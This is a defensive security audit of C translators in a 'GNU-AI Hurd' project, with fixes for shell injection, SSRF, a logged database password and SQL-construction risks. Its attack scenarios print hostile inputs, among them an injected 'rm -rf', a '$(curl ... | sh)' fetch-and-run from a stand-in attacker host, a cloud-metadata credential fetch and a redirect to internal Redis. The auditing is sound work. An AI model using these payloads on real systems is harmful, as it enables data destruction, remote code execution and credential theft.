# Offensive security review — GNU-AI Hurd translators

**Date**: 2026-12-20
**Team**: offensive-team
**Scope**: `data-base-translator/src/*.c`, `httpfs-translator/src/*.c`, `neuron-translator/src/*.c`, `agent-translator/src/*.c`, `inference-translator/src/*.c`

---

## Executive summary

| Component | Severe findings (CRITICAL/HIGH) | Medium findings |
|---|---|---|
| inference-translator | **3** | 2 |
| httpfs-translator | **2** | 1 |
| data-base-translator | **1** | 2 |
| neuron-translator | 0 | 2 |
| agent-translator | 0 | 1 |
| **Total** | **6 severe** | **8 medium** |

---

## 1. inference-translator/src/cmds.c

### 🔴 CRITICAL — Shell injection via `system()` in `cmd_workflow()`
**File:line**: `inference-translator/src/cmds.c:3592-3626` (function `cmd_workflow`, `system(cmd)` call line 3623)

**Description**: The command `python3 %s %s %s` is built with `snprintf(cmd, sizeof cmd, "python3 %s %s %s", script, sub, q)`. The `sub` parameter (sub-command: `inbox`, `projet`, `casquette`, `url`, `auto`) **is never escaped**. The `arg` parameter (supplied by the user via `/inbox`, `/projet`, etc.) is only escaped for single quotes (`'` → `'\''`), letting through all other shell metacharacters : `;`, `|`, `&&`, `\n`, backticks, `$(...)`, `>`, `<`.

**Attack scenario**: A malicious user types in the inference REPL:
```
/inbox test; rm -rf /home/claire; #
```
Ou :
```
/projet x $(curl http://attaquant.sh/shell.sh | sh)
```
The shell will execute the injected command with the privileges of the inference process (potentially root on Hurd).

**Fix**: Replace `system()` with `execvp()` with an argument array (`argv`), or at least use `shell_quote()` (already present line 216) on **all** interpolated parameters, including `sub`. Never build a shell command with unescaped user data.

---

### 🔴 CRITICAL — Shell injection via `system()` in `fetch_url_h()`
**Fichier:ligne :** `inference-translator/src/cmds.c:405-427` (fonction `fetch_url_h`, appel `system(cmd)` ligne 427)

**Description**: Although `url` is escaped via `shell_quote(q, sizeof q, url)` (line 412), the assembled `cmd` string contains fixed commands (`settrans`, `rm -rf`, `touch`) concatenated with `FETCH_MOUNT` (macro). If `FETCH_MOUNT` or `find_httpfs()` can be influenced by the environment, this becomes injectable. Moreover, the URL passed to `shell_quote` comes from `inf_url_valid()` which accepts any host (see §3).

**Attack scenario**: Via a URL containing special characters badly neutralized by `shell_quote` (check the size limits: `q[2048]`, `cmd[4600]` — a very long URL truncated could break the quoting).

**Fix**: Replace with `fork()` + `execvp("settrans", ...)`; never go through an intermediate shell.

---

### 🔴 CRITICAL — Multiple `system()` calls with user parameters
**Fichier:ligne :** `inference-translator/src/cmds.c:2199, 2245, 2371, 3227, 3623, 3910`

**Description**: Several `system()` calls run commands built with `snprintf`. Certains utilisent `shell_quote` (lignes 2195, 3224, 3908), others don't (line 2371 : `snprintf(cmd, ..., "crontab ... %s ...", script, expr, script)` where `expr` and `script` come from paths built from `path` and `log` supplied by the user).

**Attack scenario**: `/entrainement --cron "x; touch /tmp/pwned; #"` → injection into the crontab command.

**Fix**: Systematic audit of each `system()`; replace with `execvp` or at minimum `shell_quote` on all fields.

---

### 🟡 MEDIUM — Insufficient URL validation (SSRF)
**Fichier:ligne :** `inference-translator/src/text.c:432-448` (`inf_url_valid`)

**Description**: `inf_url_valid()` accepts any URL starting with `http://` or `https://` followed by a non-empty host. No check for private IPs (127.0.0.1, 10.x, 192.168.x, 169.254.x), localhost, or cloud metadata (169.254.169.254).

**Attack scenario**: `/fetch http://169.254.169.254/latest/meta-data/` → cloud credential leak. `/fetch http://127.0.0.1:8080/admin` → access to internal services.

**Fix**: Resolve the hostname and reject private/loopback/link-local IPs before the request; or use `CURLOPT_OPENSOCKETFUNCTION` to forbid these ranges on the libcurl side.

---

### 🟡 MEDIUM — Blind redirect following
**Fichier:ligne :** `inference-translator/src/cmds.c:274` (via httpfs) et `httpfs-translator/src/http.c:273`

**Description**: `CURLOPT_FOLLOWLOCATION = 1L` with `MAXREDIRS = 10`. An external server can redirect to an internal URL (SSRF via redirect).

**Fix**: Disable automatic following or validate each redirect URL against the list of forbidden hosts.

---

## 2. httpfs-translator/src/

### 🔴 CRITICAL — Total absence of SSRF protection
**File:line**: `httpfs-translator/src/httpfs.c:92-95` (URL validation) + `httpfs-translator/src/http.c:266-274` (libcurl request)

**Description**: The translator accepts any `http(s)://` URL without host filtering. `CURLOPT_FOLLOWLOCATION` is enabled, `CURLOPT_URL` receives the URL as-is. No check for private, loopback, link-local (169.254.0.0/16) IPs, or RFC1918 ranges.

**Attack scenario**: A user mounts `settrans -a /web httpfs http://169.254.169.254/latest/meta-data/iam/security-credentials/` and reads `/web/content` to exfiltrate cloud credentials. Or `httpfs http://127.0.0.1:5432/` to probe internal services. On Hurd, the translator runs with the privileges of the user who mounted it — potentially root.

**Fix**: Implement a URL validation function that: (1) resolves the hostname, (2) rejects IPs in 127.0.0.0/8, 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16, 169.254.0.0/16, ::1, fc00::/7, (3) blocks redirects to these ranges via `CURLOPT_OPENSOCKETFUNCTION`.

---

### 🔴 HIGH — Redirects followed without re-validation
**Fichier:ligne :** `httpfs-translator/src/http.c:273-274`

**Description**: `CURLOPT_FOLLOWLOCATION=1L` + `CURLOPT_MAXREDIRS=10`. An external URL can redirect to `http://localhost/` or an internal IP, bypassing any initial validation.

**Attack scenario**: `settrans -a /x httpfs http://attaquant.com/` answering `302 Location: http://127.0.0.1:6379/` → the translator queries internal Redis.

**Fix**: Use `CURLOPT_REDIR_PROTOCOLS` to restrict to http/https protocols, and `CURLOPT_OPENSOCKETFUNCTION` to validate each connection.

---

### 🟡 MEDIUM — No response size limit for full GET
**Fichier:ligne :** `httpfs-translator/src/http.c:304` (`CURLOPT_MAXFILESIZE_LARGE` uniquement pour `HTTP_MODE_META`)

**Description**: Only META mode (probe) caps the size at 1 MiB. Full GETs and RANGE have no limit → memory DoS.

**Fix**: Apply `CURLOPT_MAXFILESIZE_LARGE` to all modes with a reasonable limit.

---

## 3. data-base-translator/src/

### 🔴 HIGH — `conninfo` leak (potentially password) in debug logs
**Fichier:ligne :** `data-base-translator/src/storage_pg.c:268-269`

**Description :**
```c
debuglog (DEBUGLOG_DEBUG, "db", "connecting to PostgreSQL",
          "conninfo", pg.conninfo, "tenant_id", tenant_str, NULL);
```
The `conninfo` string (passed via `--conninfo` on the command line, e.g.: `"dbname=gnuai user=admin password=secret host=db.internal"`) is written as-is into the debug log file. Anyone with access to the log file (or to stderr if `to_stderr=true`) obtains the PostgreSQL credentials.

**Attack scenario**: An attacker with read access to the log directory (often world-readable) extracts the DB password. On a multi-user Hurd system, this leads to full database compromise.

**Fix**: Never log `conninfo`. Log only non-sensitive fields (dbname, host without credentials) or mask the `password=...` part. Use `PQconninfoParse()` to extract the safe fields.

---

### 🟡 MEDIUM — SQL construction via `snprintf` with `%ld` (tenant_id)
**Fichier:ligne :** `data-base-translator/src/storage_pg.c:91-102, 313-318, 437-444`

**Description**: Several queries are built by concatenation (`snprintf` + `PQexec`) instead of bound parameters. Currently `pg.tenant_id` is a `long` (internal numeric value, not controlled by the external user), so no direct injection. However this is a dangerous technical debt: any evolution passing a user string into these `snprintf` will create a SQL injection.

**Attack scenario**: If a future refactoring passes a `tenant_id` derived from non-numeric user input, immediate SQL injection (`'; DROP TABLE ...; --`).

**Fix**: Systematically use `PQexecParams` with bound parameters for all queries, including internal ones. Never interpolate a value into the SQL text.

---

### 🟡 MEDIUM — `where_col` interpolated into SQL (insufficient defense in depth)
**Fichier:ligne :** `data-base-translator/src/storage_pg.c:887`

**Description :**
```c
off += snprintf (sql + off, sizeof sql - off, " WHERE %s = $1", where_col);
```
`where_col` is validated against a whitelist in `contract.c:1685-1698`, so no injection today. But the validation lives in another file; if it is bypassed or modified, direct SQL injection.

**Fix**: Validate `where_col` against the whitelist **in** `pg_select` too (defense in depth), or better: pass a column enum/index instead of a string.

---

## 4. neuron-translator/src/

### 🟡 MEDIUM — Model file parsing: validation present but `layer_offsets`/`weight_offsets` read from the file without sufficient cross-check in some branches
**Fichier:ligne :** `neuron-translator/src/neuron.c:1164-1169, 1225, 1247-1248, 1452-1461, 1548-1550`

**Description**: The `.nn` model loader reads `layer_count`, `layer_offsets[]`, `weight_offsets[]`, `bias_offsets[]` directly from the file. The comments (lines 69-86) indicate that validations exist (a) layer_count vs MAX_LAYERS, (b) recomputation of totals, (c) NET_MAX_TOTAL_* guards. However, the individual offsets (`layer_offsets[i]`) read from the file do not seem to be validated against the recomputed totals in all branches — a malformed file could cause an out-of-bounds access during `fread` or later use.

**Attack scenario**: An attacker supplies a forged `.nn` file with inconsistent offsets → out-of-heap memory read (heap over-read) or translator crash.

**Fix**: After reading the offsets, check `layer_offsets[layer_count-1] + layer_sizes[...] == total_neurons` (idem for weights/biases) before any use; reject the file if inconsistent.

---

### 🟡 MEDIUM — `sscanf` with `%s` on a fixed-size buffer
**Fichier:ligne :** `neuron-translator/src/llm-cmd.c:145` (`sscanf(cmd + 4, "%511s %u%n", path, ...)`)

**Description**: Use of `%511s` in a `path[512]` buffer — the width is correct here. However other `sscanf` calls (lines 127, 215, 247, 257, 293) do not use a maximum width for integers, which is acceptable for numeric types but risky if the format evolves.

**Fix**: Full audit of the `sscanf` calls; always bound `%s` with a maximum width.

---

## 5. agent-translator/src/

### 🟡 MEDIUM — Incomplete JSON escaping in `build_agent_cmd`
**Fichier:ligne :** `agent-translator/src/agent-core.c:64-80`

**Description**: The JSON escaping of the prompt (lines 69-75) only handles `"` et `\\`. Control characters (\n, \r, \t, \x00-\x1f) are not escaped, which can break the JSON sent to the orchestrator or, worst case, allow JSON injection if the orchestrator reparses naively.

**Attack scenario**: A prompt containing a `\x00` character or a raw newline can truncate or alter the JSON command sent to `/orchestrate`.

**Fix**: Use a complete JSON escaping function (like `json_escape` already present in `inference-translator/src/cmds.c:3630+`) that handles all control characters.

---

## 6. Summary of priority fixes

| Priority | Finding | Action |
|---|---|---|
| P0 | Shell injection `cmd_workflow` (cmds.c:3623) | Replace `system()` with `execvp()` |
| P0 | httpfs SSRF (httpfs.c:92 + http.c:266) | Filter private/loopback/link-local IPs |
| P1 | conninfo leak in logs (storage_pg.c:268) | Never log credentials |
| P1 | Multiple `system()` (cmds.c:427,2199,2371,3227,3910) | Audit + `execvp` or systematic `shell_quote` |
| P2 | Weak URL validation (text.c:432) | Add SSRF filtering on the inference side too |
| P2 | Redirects followed without re-validation (http.c:273) | `CURLOPT_OPENSOCKETFUNCTION` |
| P3 | `where_col` in SQL (storage_pg.c:887) | Defense in depth in `pg_select` |
| P3 | Incomplete JSON escaping (agent-core.c:64) | Escape all control characters |

---

*Report generated by the offensive team — modifies no source file.*
